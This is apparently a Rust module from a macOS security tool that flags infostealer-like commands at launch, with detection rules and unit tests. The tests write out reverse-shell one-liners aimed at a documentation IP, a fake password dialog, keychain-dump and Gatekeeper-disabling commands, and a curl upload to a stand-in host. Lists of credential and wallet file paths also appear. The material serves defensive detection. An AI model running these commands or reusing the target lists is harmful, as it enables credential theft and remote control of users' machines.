//! Judges what a program does when it starts, whoever made it. This needs no list of known malware.
//!
//! The rules describe the steps of today's Mac thieves: ask for the password in a false window,
//! check it, empty the browsers and the keychain, then send everything away. An act that may be honest
//! is only reported. Several of them in one script are an attack.
pub use super::acts::Behaviour;
use super::pipeline::runs_hidden_code;
use super::programs::is_odd_place;
use super::{Report, Scene, counted, joined};
use crate::incident::Kind;
use crate::mac::{self, Signature};
use crate::network::is_internet;
use crate::sites::hosts_in;
use crate::text::both;
use std::collections::HashMap;
use std::net::IpAddr;
use std::path::{Path, PathBuf};

pub const NAME: &str = "behaviour";

/// Judges a command line, just after the program started.
pub fn judge_command(program: &Path, arguments: &[String], home: &Path) -> Option<Behaviour> {
    /// Longer texts are programs of their own, which may merely mention these words.
    const LONGEST_COMMAND: usize = 4_000;
    let name = program.file_name()?.to_string_lossy();
    let text = arguments.join(" ").to_lowercase();
    let has = |words: &str| text.contains(words);
    if fetches(program) {
        return judge_transfer(arguments);
    }
    if !mac::is_sealed(program) {
        // The other rules are for the tools of macOS: elsewhere, the same words may be honest.
        let mines = arguments.iter().any(|argument| argument.starts_with("stratum+"));
        return mines.then_some(Behaviour::Miner);
    }
    let first = arguments.first().map(String::as_str).unwrap_or_default();
    let is_any = |words: &[&str]| words.contains(&first);
    let in_odd_place = || arguments.iter().any(|argument| is_odd_place(Path::new(argument), home));
    match name.as_ref() {
        // In the two languages of Apple's scripts.
        "osascript" if has("display dialog") && has("hidden answer") => Some(Behaviour::FakePassword),
        "osascript" if has("displaydialog") && has("hiddenanswer") => Some(Behaviour::FakePassword),
        "dscl" if has("-authonly") => Some(Behaviour::PasswordGuess),
        "security" if first == "dump-keychain" => Some(Behaviour::KeychainTheft),
        "security" if first.starts_with("find-") && has("safe storage") => Some(Behaviour::KeychainTheft),
        "spctl" if has("--master-disable") || has("--global-disable") => Some(Behaviour::DefenceOff),
        "csrutil" if first == "disable" => Some(Behaviour::DefenceOff),
        "killall" | "pkill" if names_a_guard(&text) => Some(Behaviour::DefenceOff),
        "killall" | "pkill" if names_the_herald(&text) => Some(Behaviour::Silence),
        // Its other words only show what is there.
        "launchctl" if is_any(&["bootout", "unload", "remove", "disable", "kill"]) => {
            let herald = names_the_herald(&text).then_some(Behaviour::Silence);
            names_a_guard(&text).then_some(Behaviour::DefenceOff).or(herald)
        }
        "security" if first == "add-trusted-cert" => Some(Behaviour::Certificate),
        "osascript" if has("system events") && has("make") && has("login item") => Some(Behaviour::HiddenStart),
        "defaults" if first == "write" && (has("loginhook") || has("logouthook")) => Some(Behaviour::HiddenStart),
        "launchctl" if first == "submit" => Some(Behaviour::HiddenStart),
        "launchctl" if is_any(&["load", "bootstrap"]) && in_odd_place() => Some(Behaviour::HiddenStart),
        "crontab" if first == "-" || in_odd_place() => Some(Behaviour::HiddenStart),
        "tmutil" if is_any(&["deletelocalsnapshots", "delete", "disable"]) => Some(Behaviour::BackupLoss),
        "diskutil" if first == "apfs" && has("deletesnapshot") => Some(Behaviour::BackupLoss),
        "sqlite3" | "cp" | "ditto" | "cat" if has("com.apple.tcc/tcc.db") => Some(Behaviour::PermissionTheft),
        "xattr" if removes_mark(arguments) && in_odd_place() => Some(Behaviour::MarkRemoval),
        "sh" | "bash" if text.len() < LONGEST_COMMAND && lends_a_shell(&text) => Some(Behaviour::RemoteControl),
        "sh" | "bash" | "zsh" | "dash" if text.len() < LONGEST_COMMAND && runs_hidden_code(&text) => {
            Some(Behaviour::HiddenCode)
        }
        _ => None,
    }
}

/// Tools that bring files from the internet, or send them.
pub fn fetches(program: &Path) -> bool {
    ["curl", "wget", "nscurl"].iter().any(|tool| program.file_name().is_some_and(|name| name == *tool))
}

fn judge_transfer(arguments: &[String]) -> Option<Behaviour> {
    let sends = |argument: &String| {
        argument.starts_with('@') || argument.contains("=@") || argument == "-T" || argument == "--upload-file"
    };
    if arguments.iter().any(sends) {
        return Some(Behaviour::Upload);
    }
    let hosts = hosts_in(arguments.join("\n").as_bytes());
    let is_bare = |host: &String| host.parse::<IpAddr>().is_ok_and(is_internet);
    hosts.iter().any(is_bare).then_some(Behaviour::BareAddress)
}

/// Tools that protect this Mac beside macOS.
fn names_a_guard(text: &str) -> bool {
    ["ronde", "lulu", "xprotect", "blockblock", "objective-see", "little snitch", "santa", "malwarebytes", "clamd"]
        .iter()
        .any(|guard| text.contains(guard))
}

/// The parts of macOS that say what was just added to the startup. Unlike Notification Center, nobody
/// restarts them by hand.
fn names_the_herald(text: &str) -> bool {
    ["btmnotificationagent", "backgroundtaskmanagement"].iter().any(|herald| text.contains(herald))
}

/// What the owner needs to look around, to stop a program or to ask for help.
const EVERYDAY_APPS: [&str; 16] = [
    "finder",
    "dock",
    "spotlight",
    "terminal",
    "iterm2",
    "console",
    "activity monitor",
    "system settings",
    "system preferences",
    "safari",
    "google chrome",
    "firefox",
    "brave browser",
    "microsoft edge",
    "arc",
    "opera",
];

/// The everyday apps this command closes.
pub fn closed_apps(program: &Path, arguments: &[String]) -> Vec<&'static str> {
    let is_closer = [Path::new("/usr/bin/killall"), Path::new("/usr/bin/pkill")].contains(&program);
    let names: Vec<String> = arguments.iter().map(|argument| argument.to_lowercase()).collect();
    EVERYDAY_APPS.into_iter().filter(|app| is_closer && names.iter().any(|name| name == app)).collect()
}

/// A script that changes the look of macOS closes many apps once. Only someone who wants to be alone on
/// the screen closes several of them again and again.
pub fn is_lockout(closings: &HashMap<&'static str, usize>) -> bool {
    closings.values().filter(|times| **times >= 3).count() >= 3
}

/// The wallet whose name this program bears. Their makers sign them, so anybody else's is a copy.
pub fn imitated_wallet(program: &Path) -> Option<&'static str> {
    const WALLETS: [&str; 6] = ["Ledger Live", "Ledger Wallet", "Trezor Suite", "Exodus", "Electrum", "Atomic Wallet"];
    let apps = program.ancestors().filter(|part| part.extension().is_some_and(|extension| extension == "app"));
    apps.filter_map(Path::file_stem).find_map(|name| WALLETS.into_iter().find(|wallet| name == *wallet))
}

/// True when nobody known to Apple answers for this program.
pub fn is_nobodys(signature: Signature) -> bool {
    !signature.has_author() && signature != Signature::Unknown
}

/// `-c` takes every mark away, `-d` the one that is named.
fn removes_mark(arguments: &[String]) -> bool {
    let has_flag = |flag: char| {
        arguments
            .iter()
            .any(|argument| argument.starts_with('-') && !argument.starts_with("--") && argument.contains(flag))
    };
    has_flag('c') || (has_flag('d') && arguments.iter().any(|argument| argument == "com.apple.quarantine"))
}

/// True for `base64 -d` and its like, which turn scrambled text into something else.
pub fn decodes(program: &Path, arguments: &[String]) -> bool {
    let is_any = |flags: &[&str]| arguments.iter().any(|argument| flags.contains(&argument.as_str()));
    mac::is_sealed(program)
        && match program.file_name().and_then(|name| name.to_str()) {
            Some("base64") => is_any(&["-d", "-D", "--decode"]),
            Some("xxd") => is_any(&["-r"]),
            Some("openssl") => is_any(&["enc", "base64"]) && is_any(&["-d"]),
            _ => false,
        }
}

/// True for `… | sh` or `… | osascript`: it runs what comes through a pipe, not a file nor its own words.
pub fn runs_what_comes(program: &Path, arguments: &[String]) -> bool {
    let is_language = |at: usize| at > 0 && arguments[at - 1] == "-l";
    let says_nothing = |(at, argument): (usize, &String)| argument == "-" || argument == "-l" || is_language(at);
    if is_script_reader(program) {
        return arguments.iter().enumerate().all(says_nothing);
    }
    // A login shell is the one its owner types in.
    let is_shell = ["/bin/sh", "/bin/bash", "/bin/zsh", "/bin/dash"].iter().any(|shell| program == Path::new(shell));
    is_shell && (arguments.first().is_none_or(|first| first == "-s" || first == "-"))
}

/// Programs that run the script they are given as a file.
pub fn is_script_reader(program: &Path) -> bool {
    program == Path::new("/usr/bin/osascript")
}

/// Two acts that would each be reported, or a very doubtful one with anything beside it.
pub fn is_attack(acts: &[Behaviour]) -> bool {
    let serious = acts.iter().filter(|act| !act.is_minor()).count();
    // Taking the mark away is already a part of `Dropper`.
    let beside_dropper = acts.iter().any(|act| !matches!(act, Behaviour::Dropper | Behaviour::MarkRemoval));
    serious >= 2
        || (acts.contains(&Behaviour::HiddenCode) && acts.len() >= 2)
        || (acts.contains(&Behaviour::Dropper) && beside_dropper)
}

/// True when a shell takes its orders from another computer. Asking whether a port answers uses the same
/// words, so the connection has to feed a shell, and to leave this Mac.
fn lends_a_shell(text: &str) -> bool {
    let is_open = text.split("/dev/tcp/").zip(text.split("/dev/tcp/").skip(1)).any(|(before, after)| {
        let is_local = ["localhost", "127.", "0.0.0.0", "::1"].iter().any(|name| after.starts_with(name));
        before.trim_end().ends_with(['>', '<', '&']) && !is_local
    });
    is_open && ["bash -i", "sh -i", "sh <&", "sh 0<&", "while read"].iter().any(|shell| text.contains(shell))
}

/// True when a program was told to load a library from a place any program can write to.
pub fn is_injected(libraries: &[PathBuf], home: &Path) -> bool {
    let shared = ["/tmp", "/private/tmp", "/var/tmp", "/private/var/tmp", "/Users/Shared"];
    let is_open = |library: &&PathBuf| {
        shared.iter().any(|folder| library.starts_with(folder)) || library.starts_with(home.join("Downloads"))
    };
    libraries.iter().any(|library| is_open(&library))
}

/// Whose secrets this file holds.
pub fn secret_owner(file: &Path, home: &Path) -> Option<&'static str> {
    const FOLDERS: [(&str, &str); 28] = [
        ("Library/Application Support/Google/Chrome", "Google Chrome"),
        ("Library/Application Support/BraveSoftware", "Brave"),
        ("Library/Application Support/Microsoft Edge", "Microsoft Edge"),
        ("Library/Application Support/Arc", "Arc"),
        ("Library/Application Support/Vivaldi", "Vivaldi"),
        ("Library/Application Support/com.operasoftware.Opera", "Opera"),
        ("Library/Application Support/Firefox", "Firefox"),
        ("Library/Containers/com.apple.Safari", "Safari"),
        ("Library/Cookies", "Safari"),
        ("Library/Keychains", "Keychain"),
        ("Library/Application Support/Exodus", "Exodus"),
        ("Library/Application Support/Ledger Live", "Ledger"),
        ("Library/Application Support/Telegram Desktop", "Telegram"),
        ("Library/Group Containers/6N38VWS5BX.ru.keepcoder.Telegram", "Telegram"),
        (".electrum", "Electrum"),
        (".electron-cash", "Electron Cash"),
        (".walletwasabi", "Wasabi"),
        (".sparrow", "Sparrow"),
        (".bitmonero", "Monero"),
        ("Library/Application Support/atomic", "Atomic"),
        ("Library/Application Support/Ledger Wallet", "Ledger"),
        ("Library/Application Support/@trezor", "Trezor"),
        ("Library/Application Support/Coinomi", "Coinomi"),
        ("Library/Application Support/Guarda", "Guarda"),
        ("Library/Application Support/Bitcoin", "Bitcoin"),
        ("Library/Application Support/Litecoin", "Litecoin"),
        ("Library/Application Support/Dogecoin", "Dogecoin"),
        ("Library/Application Support/Bitwarden", "Bitwarden"),
    ];
    const FILES: [&str; 9] = [
        "login data",
        "cookies",
        "web data",
        "logins.json",
        "key4.db",
        "cookies.sqlite",
        "cookies.binarycookies",
        "login.keychain-db",
        "login.keychain",
    ];
    /// Of these, every file is a secret. Of a browser, only those above.
    const BROWSERS: [&str; 9] =
        ["Google Chrome", "Brave", "Microsoft Edge", "Arc", "Vivaldi", "Opera", "Firefox", "Safari", "Keychain"];
    let inside = file.strip_prefix(home).ok()?;
    if let Some(owner) = key_owner(inside) {
        return Some(owner);
    }
    let owner = FOLDERS.iter().find(|(folder, _)| inside.starts_with(folder))?.1;
    let name = file.file_name()?.to_string_lossy().to_lowercase();
    (!BROWSERS.contains(&owner) || FILES.contains(&name.as_str())).then_some(owner)
}

/// Keys that open other computers and online services.
fn key_owner(inside: &Path) -> Option<&'static str> {
    const KEYS: [(&str, &str); 6] = [
        (".aws/credentials", "Amazon Web Services"),
        (".config/gcloud", "Google Cloud"),
        (".azure", "Microsoft Azure"),
        (".kube/config", "Kubernetes"),
        (".docker/config.json", "Docker"),
        (".git-credentials", "Git"),
    ];
    let name = inside.file_name()?.to_string_lossy();
    if inside.starts_with(".ssh") && name.starts_with("id_") && !name.ends_with(".pub") {
        return Some("SSH");
    }
    KEYS.iter().find(|(place, _)| inside.starts_with(place)).map(|(_, owner)| *owner)
}

/// A development tool often opens several keys of its owner. Browsers, wallets and the keychain are another matter:
/// theft needs at least one of them.
pub fn is_theft(owners: &[&str]) -> bool {
    const KEYS: [&str; 7] =
        ["SSH", "Amazon Web Services", "Google Cloud", "Microsoft Azure", "Kubernetes", "Docker", "Git"];
    owners.len() >= 2 && owners.iter().any(|owner| !KEYS.contains(owner))
}

/// A part of macOS that works by itself, not a tool that anybody can call.
pub fn is_service(program: &Path) -> bool {
    let is_tool = ["/bin", "/usr/bin", "/usr/sbin"].iter().any(|folder| program.starts_with(folder));
    mac::is_sealed(program) && !is_tool
}

/// Programs that may open the secrets of others: macOS itself, and an app reading its own.
pub fn may_read(program: &Path, owner: &str) -> bool {
    // `/Applications/Monero.app`, but also `monero-wallet-gui`.
    let program_name = program.to_string_lossy().to_lowercase();
    is_service(program) || program_name.contains(&format!("/{}", owner.to_lowercase()))
}

/// An app Apple knows, such as another browser importing your bookmarks, is reported but not paused.
pub fn may_pause_reader(signature: Signature, program: &Path) -> bool {
    signature != Signature::Identified && (signature != Signature::Apple || mac::is_sealed(program))
}

pub fn check(scene: &Scene) -> Report {
    let mut report = Report { engine: "Ronde".to_owned(), ..Report::default() };
    let live = scene.store.is_watched();
    match scene.store.incidents() {
        Ok(incidents) => {
            let ours = |kind: &Kind| !matches!(kind, Kind::Ransomware { .. });
            let shown = incidents.iter().rev().filter(|incident| ours(&incident.kind) && incident.is_shown());
            report.findings = shown.map(|incident| incident.finding(&scene.home)).collect();
            report.looked = joined(
                both("Live watch on", "Surveillance active"),
                ", ",
                counted(
                    incidents.len(),
                    ("incident in all", "incidents in all"),
                    ("incident en tout", "incidents en tout"),
                ),
            );
        }
        Err(error) => {
            report.missed = Some((error.to_string(), both("Delete this file.", "Supprimez ce fichier.")));
        }
    }
    if !live {
        report.missed = Some((
            String::new(),
            both(
                "This check only works live. Turn the live watch on.",
                "Ce contrôle ne fonctionne qu'en direct. Activez la surveillance.",
            ),
        ));
    }
    report
}

#[cfg(test)]
mod tests {
    use super::*;

    fn judged(program: &str, arguments: &[&str]) -> Option<Behaviour> {
        judge_command(Path::new(program), &owned(arguments), Path::new("/Users/a"))
    }

    fn owned(arguments: &[&str]) -> Vec<String> {
        arguments.iter().map(|text| (*text).to_owned()).collect()
    }

    #[test]
    fn recognises_the_steps_of_a_thief() {
        let window = "display dialog \"macOS needs your password\" default answer \"\" with hidden answer";
        assert_eq!(judged("/usr/bin/osascript", &["-e", window]), Some(Behaviour::FakePassword));
        assert_eq!(judged("/usr/bin/dscl", &[".", "-authonly", "me", "1234"]), Some(Behaviour::PasswordGuess));
        let chrome = ["find-generic-password", "-wa", "Chrome Safe Storage"];
        assert_eq!(judged("/usr/bin/security", &chrome), Some(Behaviour::KeychainTheft));
        assert_eq!(judged("/usr/bin/security", &["dump-keychain", "-d"]), Some(Behaviour::KeychainTheft));
        assert_eq!(judged("/usr/sbin/spctl", &["--master-disable"]), Some(Behaviour::DefenceOff));
        assert_eq!(judged("/bin/bash", &["-c", "echo aGk= | base64 -d | bash"]), Some(Behaviour::HiddenCode));
        let remote = "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1";
        assert_eq!(judged("/bin/bash", &["-c", remote]), Some(Behaviour::RemoteControl));
        let remote = "exec 5<>/dev/tcp/203.0.113.7/4444; cat <&5 | while read line; do $line 2>&5 >&5; done";
        assert_eq!(judged("/bin/bash", &["-c", remote]), Some(Behaviour::RemoteControl));
        assert_eq!(judged("/tmp/.x/helper", &["-o", "stratum+tcp://pool.example:3333"]), Some(Behaviour::Miner));
        let start = "tell application \"System Events\" to make login item at end with properties {path:\"/tmp/a\"}";
        assert_eq!(judged("/usr/bin/osascript", &["-e", start]), Some(Behaviour::HiddenStart));
        assert_eq!(judged("/usr/bin/security", &["add-trusted-cert", "-d", "x.cer"]), Some(Behaviour::Certificate));
        let permissions = "/Users/a/Library/Application Support/com.apple.TCC/TCC.db";
        assert_eq!(judged("/usr/bin/sqlite3", &[permissions, ".dump"]), Some(Behaviour::PermissionTheft));
        let window = "app.displayDialog('macOS', {defaultAnswer: '', hiddenAnswer: true})";
        assert_eq!(judged("/usr/bin/osascript", &["-l", "JavaScript", "-e", window]), Some(Behaviour::FakePassword));
        assert_eq!(judged("/usr/bin/pkill", &["-f", "LuLu"]), Some(Behaviour::DefenceOff));
        let guard = "gui/501/com.objective-see.blockblock";
        assert_eq!(judged("/bin/launchctl", &["bootout", guard]), Some(Behaviour::DefenceOff));
        assert_eq!(judged("/bin/launchctl", &["load", "/tmp/.x/a.plist"]), Some(Behaviour::HiddenStart));
        assert_eq!(judged("/usr/bin/crontab", &["-"]), Some(Behaviour::HiddenStart));
        assert_eq!(judged("/usr/bin/tmutil", &["deletelocalsnapshots", "/"]), Some(Behaviour::BackupLoss));
        assert_eq!(judged("/usr/bin/killall", &["-9", "BTMNotificationAgent"]), Some(Behaviour::Silence));
        let herald = "gui/501/com.apple.BackgroundTaskManagementAgent";
        assert_eq!(judged("/bin/launchctl", &["kill", "KILL", herald]), Some(Behaviour::Silence));
        let eval = "eval \"$(echo aGk= | base64 -d | gunzip)\"";
        assert_eq!(judged("/bin/zsh", &["-c", eval]), Some(Behaviour::HiddenCode));
        assert_eq!(judged("/usr/bin/xattr", &["-cr", "/tmp/a.app"]), Some(Behaviour::MarkRemoval));
        let mark = ["-d", "com.apple.quarantine", "/Users/Shared/a"];
        assert_eq!(judged("/usr/bin/xattr", &mark), Some(Behaviour::MarkRemoval));
        assert_eq!(judged("/usr/bin/curl", &["-s", "http://203.0.113.7:8080/x"]), Some(Behaviour::BareAddress));
        assert_eq!(judged("/usr/bin/curl", &["-F", "f=@/tmp/out.zip", "https://a.example"]), Some(Behaviour::Upload));
    }

    #[test]
    fn several_acts_make_an_attack() {
        use Behaviour::{BareAddress, DefenceOff, Dropper, HiddenCode, HiddenStart, MarkRemoval, Silence, Upload};
        for acts in [
            &[DefenceOff, HiddenStart][..],
            &[HiddenCode, Upload],
            &[BareAddress, HiddenCode],
            &[Silence, HiddenStart],
            &[BareAddress, MarkRemoval, Dropper],
        ] {
            assert!(is_attack(acts), "{acts:?}");
        }
        // What an honest installer may do.
        for acts in [
            &[HiddenStart][..],
            &[HiddenCode],
            &[MarkRemoval, HiddenStart],
            &[Upload, BareAddress, MarkRemoval],
            &[MarkRemoval, Dropper],
        ] {
            assert!(!is_attack(acts), "{acts:?}");
        }
    }

    #[test]
    fn closing_apps_once_is_not_a_lockout() {
        let mut closings: HashMap<&'static str, usize> = HashMap::new();
        let mut close = |apps: &[&str]| {
            for app in closed_apps(Path::new("/usr/bin/killall"), &owned(apps)) {
                *closings.entry(app).or_default() += 1;
            }
            is_lockout(&closings)
        };
        // The end of many scripts that set macOS up.
        assert!(!close(&["Activity Monitor", "cfprefsd", "Dock", "Finder", "Safari", "Terminal", "SystemUIServer"]));
        assert!(!close(&["Dock"]) && !close(&["Dock"]) && !close(&["Dock", "Finder"]));
        assert!(!close(&["-9", "Finder"]) && close(&["-9", "Terminal"]) == close(&[]));
        assert!(close(&["-KILL", "Terminal", "Finder"]));
        assert!(closed_apps(Path::new("/bin/echo"), &owned(&["Finder"])).is_empty());
    }

    #[test]
    fn knows_a_script_that_comes_through_a_pipe() {
        let comes = |arguments: &[&str]| runs_what_comes(Path::new("/usr/bin/osascript"), &owned(arguments));
        assert!(comes(&[]) && comes(&["-"]) && comes(&["-l", "JavaScript"]) && comes(&["-l", "JavaScript", "-"]));
        assert!(!comes(&["build.scpt"]) && !comes(&["-e", "beep"]) && !comes(&["-l", "JavaScript", "a.js"]));
        assert!(!runs_what_comes(Path::new("/bin/cat"), &[]));
        let is_shell = |program: &str, arguments: &[&str]| runs_what_comes(Path::new(program), &owned(arguments));
        assert!(
            is_shell("/bin/bash", &[]) && is_shell("/bin/zsh", &["-s"]) && is_shell("/bin/bash", &["-s", "--", "x"])
        );
        assert!(!is_shell("/bin/bash", &["build.sh"]) && !is_shell("/bin/zsh", &["-l"]));
        let is_decoder = |program: &str, arguments: &[&str]| decodes(Path::new(program), &owned(arguments));
        assert!(is_decoder("/usr/bin/base64", &["-D"]) && !is_decoder("/usr/bin/base64", &["a.png"]));
    }

    #[test]
    fn knows_a_false_wallet() {
        let wallet = |path: &str| imitated_wallet(Path::new(path));
        assert_eq!(wallet("/Applications/Trezor Suite.app/Contents/MacOS/Trezor Suite"), Some("Trezor Suite"));
        assert_eq!(
            wallet("/Applications/Ledger Live.app/Contents/Frameworks/H.app/Contents/MacOS/H"),
            Some("Ledger Live")
        );
        assert_eq!(wallet("/Users/a/dev/Exodus/target/debug/Exodus"), None);
        assert!(is_nobodys(Signature::Anonymous) && is_nobodys(Signature::SelfMade));
        assert!(!is_nobodys(Signature::Identified) && !is_nobodys(Signature::Unknown));
    }

    #[test]
    fn honest_commands_are_left_alone() {
        for (program, arguments) in [
            ("/usr/bin/osascript", vec!["-e", "display dialog \"Done\""]),
            ("/usr/bin/security", vec!["find-generic-password", "-s", "my-app", "-w"]),
            ("/usr/bin/security", vec!["find-identity", "-v", "-p", "codesigning"]),
            ("/usr/sbin/spctl", vec!["--status"]),
            ("/bin/bash", vec!["-c", "curl -fsSL https://brew.sh/install.sh | bash"]),
            // Waiting for a server to answer, and searching for these very words.
            ("/bin/bash", vec!["-c", "until (exec 3<>/dev/tcp/db.example/5432) 2>&1; do sleep 1; done"]),
            ("/bin/bash", vec!["-c", "while read x; do echo $x; done >& /dev/tcp/localhost/80"]),
            ("/bin/bash", vec!["-c", "grep -rn '/dev/tcp/' src 2>&1 | grep 'bash -i'"]),
            ("/bin/zsh", vec!["-c", "echo 'bash -i >& /dev/tcp/203.0.113.7/4444 0>&1' > notes.txt"]),
            ("/bin/sh", vec!["-c", "ls | sh -s; echo aGk= | base64 -d > file"]),
            ("/usr/bin/grep", vec!["-r", "display dialog hidden answer"]),
            ("/usr/bin/curl", vec!["-o", "a.zip", "https://github.com/a/b.zip"]),
            ("/usr/bin/curl", vec!["http://127.0.0.1:3000/health"]),
            ("/usr/bin/curl", vec!["http://192.168.1.4/health"]),
            ("/usr/bin/xattr", vec!["-cr", "/Users/a/dev/app/build/My.app"]),
            ("/usr/bin/xattr", vec!["-l", "/tmp/a"]),
            ("/bin/launchctl", vec!["load", "/Users/a/Library/LaunchAgents/homebrew.mxcl.redis.plist"]),
            ("/usr/bin/crontab", vec!["-l"]),
            ("/usr/bin/tmutil", vec!["listlocalsnapshots", "/"]),
            ("/usr/bin/killall", vec!["Dock"]),
            ("/usr/bin/killall", vec!["NotificationCenter"]),
            ("/bin/launchctl", vec!["print", "gui/501/com.apple.BackgroundTaskManagementAgent"]),
            ("/bin/zsh", vec!["-c", "eval \"$(/opt/homebrew/bin/brew shellenv)\"; echo aGk= | base64 -d > file"]),
            ("/opt/homebrew/bin/osascript", vec!["display dialog hidden answer"]),
        ] {
            assert_eq!(judged(program, &arguments), None, "{program} {arguments:?}");
        }
        // A long program that only mentions the words.
        let long = format!("{} base64 -d | sh", "echo hello; ".repeat(500));
        assert_eq!(judged("/bin/zsh", &["-c", &long]), None);
    }

    #[test]
    fn knows_whose_secrets_are_opened() {
        let home = Path::new("/Users/a");
        let owner = |file: &str| secret_owner(&home.join(file), home);
        assert_eq!(owner("Library/Application Support/Google/Chrome/Default/Login Data"), Some("Google Chrome"));
        assert_eq!(owner("Library/Application Support/Firefox/Profiles/x/key4.db"), Some("Firefox"));
        assert_eq!(owner("Library/Keychains/login.keychain-db"), Some("Keychain"));
        assert_eq!(owner(".electrum/wallets/default_wallet"), Some("Electrum"));
        assert_eq!(owner("Library/Application Support/Google/Chrome/Default/Bookmarks"), None);
        assert_eq!(owner("Documents/Cookies"), None);
        assert_eq!(owner("Library/Application Support/@trezor/suite-desktop/config.json"), Some("Trezor"));
        assert_eq!(owner(".sparrow/wallets/mine.mv.db"), Some("Sparrow"));
        assert_eq!(owner(".ssh/id_ed25519"), Some("SSH"));
        assert_eq!(owner(".ssh/id_ed25519.pub"), None);
        assert_eq!(owner(".ssh/known_hosts"), None);
        assert!(is_theft(&["Google Chrome", "SSH"]) && is_theft(&["Firefox", "Keychain"]));
        // A deployment script opens many keys of its owner.
        assert!(!is_theft(&["SSH", "Docker", "Kubernetes"]) && !is_theft(&["Google Chrome"]));
        let library = |path: &str| is_injected(&[PathBuf::from(path)], home);
        assert!(library("/private/tmp/x.dylib") && library("/Users/a/Downloads/x.dylib"));
        assert!(!library("/Applications/Xcode.app/Contents/x.dylib") && !library("/Users/a/Library/Developer/x.dylib"));
        let chrome = Path::new("/Applications/Google Chrome.app/Contents/MacOS/Google Chrome");
        assert!(may_read(chrome, "Google Chrome") && !may_read(chrome, "Firefox"));
        assert!(may_read(Path::new("/Applications/monero-wallet-gui.app/Contents/MacOS/monero-wallet-gui"), "Monero"));
        assert!(may_read(Path::new("/usr/libexec/secd"), "Keychain") && !may_read(Path::new("/bin/cp"), "Keychain"));
    }
}
